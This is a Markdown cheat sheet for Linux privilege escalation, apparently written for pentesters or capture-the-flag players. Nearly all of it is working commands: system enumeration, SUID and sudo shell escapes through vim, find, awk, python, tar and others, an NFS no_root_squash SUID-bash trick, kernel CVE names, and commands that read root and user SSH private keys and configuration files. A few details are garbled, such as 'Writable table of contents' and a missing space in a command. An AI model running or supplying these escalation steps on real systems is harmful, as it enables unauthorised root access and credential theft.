# Quick Reference Guide to Linux Privilege Escalation

## Quick Enumeration Script

```bash
# LinPEAS style enumeration
# 1. Check the current user and permissions.
id; whoami; sudo -l

# 2. Check SUID files
find / -perm -4000 2>/dev/null

# 3. Check the available `sudo` commands
sudo -l

# 4. Check the crontab
cat /etc/crontab
ls -la /etc/cron.d/

# 5. Check the network.
netstat -tulpn
ss -tulpn

# 6. Inspection Services
ps aux | grep root
systemctl list-units --type=service

# 7. Check the writable directory
find / -writable -type d 2>/dev/null | grep -v proc

# 8. Check the kernel version
uname -a
cat /etc/issue

# 9. Check the sudo version (CVE)
sudo --version

# 10. Check the polkit version
pkexec --version
```

## Common Privilege Escalation Paths

### 1. SUID privilege escalation

```bash
# Commonly available SUIDs
nmap:        nmap --interactive; !sh
vim:         vim -c ':!/bin/sh'
less:        less /etc/passwd; !/bin/sh
more:        more /etc/passwd; !/bin/sh
awk:         awk 'BEGIN {system("/bin/sh")}'
find:        find . -exec /bin/sh -p \; -quit
python:      python -c 'import os; os.system("/bin/sh")'
perl:        perl -e 'exec "/bin/sh";'
ruby:        ruby -e 'exec "/bin/sh"'
bash:        bash -p
sh:          sh
```

### 2. Sudo privilege escalation

```bash
# Use `sudo-l` to view the available commands.
# Common commands used for privilege escalation
sudo git help config; !/bin/sh
sudo less /etc/passwd; !/bin/sh
sudo vim; :!/bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find . -exec /bin/sh -p \; -quit
sudo python -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh"'
sudo ruby -e 'exec "/bin/sh"'
sudo lua -e 'os.execute("/bin/sh")'
```

### 3. Cron privilege escalation

```bash
# Check the cron tasks
cat /etc/crontab
ls -la /etc/cron.d/
# If the cron job runs with root privileges and is writable
# Modify the script to add malicious commands.
```

### 4. NFS privilege escalation

```bash
# If /home has no_root_squash enabled
# Mounted from another machine
mount -t nfs target:/home /tmp/nfs
cp /bin/bash /tmp/nfs/bash_suid
chmod +s /tmp/nfs/bash_suid
# On the target machine, execute `/tmp/nfs/bash_suid-p`
```

### 5. Kernel Vulnerabilities

```python
# Search for available exploits
# Common vulnerabilities:
# - dirtycow (CVE-2016-5195)
# - docker breakout
# - overlayfs (CVE-2021-3493)
# - Polkit (CVE-2021-4034) / PwnKit
# - etc.
```

### 6. Password Reuse

```bash
# Check the readable configuration file.
cat /etc/mysql/my.cnf
cat /var/www/html/config.php
cat /home/*/.ssh/id_rsa
cat /root/.ssh/id_rsa
# If you find the password, try `su root` or `ssh root@localhost`.
```

## Sensitive File Locations

```
/etc/passwd          # Can be written to by some systems.
/etc/shadow          # Generally unreadable
/root/.ssh/          # root SSH private key
/home/*/.ssh/       # User SSH private key
/var/www/html/       # Web directory (may contain configuration files)
/tmp/                # Writable table of contents (for placing the payload)
/etc/cron.d/         # Cronconfigure
/proc/self/environ   # Environment variables (including sensitive information)
/proc/self/fd/       # File descriptors (which may leak information)
```

## GTFOBins (sudo suid table lookup)

| Command | Privilege escalation method |
|------|---------|
| `nmap` | `nmap --interactive` → `!sh` |
| `vim` | `:!/bin/sh` |
| `less` | `!/bin/sh` |
| `more` | `!/bin/sh` |
| `awk` | `awk 'BEGIN {system("/bin/sh")}'` |
| `find` | `find . -exec /bin/sh -p \; -quit` |
| `perl` | `perl -e 'exec "/bin/sh"'` |
| `python` | `python -c 'import os; os.system("/bin/sh")'` |
| `ruby` | `ruby -e 'exec "/bin/sh"'` |
| `git` | `git help config` → `!/bin/sh` |
| `tar` | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| `zip` | `zip /tmp/test.zip /tmp/test -T -TT 'sh #'` |
| `awk` | `awk 'BEGIN {system("/bin/sh")}'` |
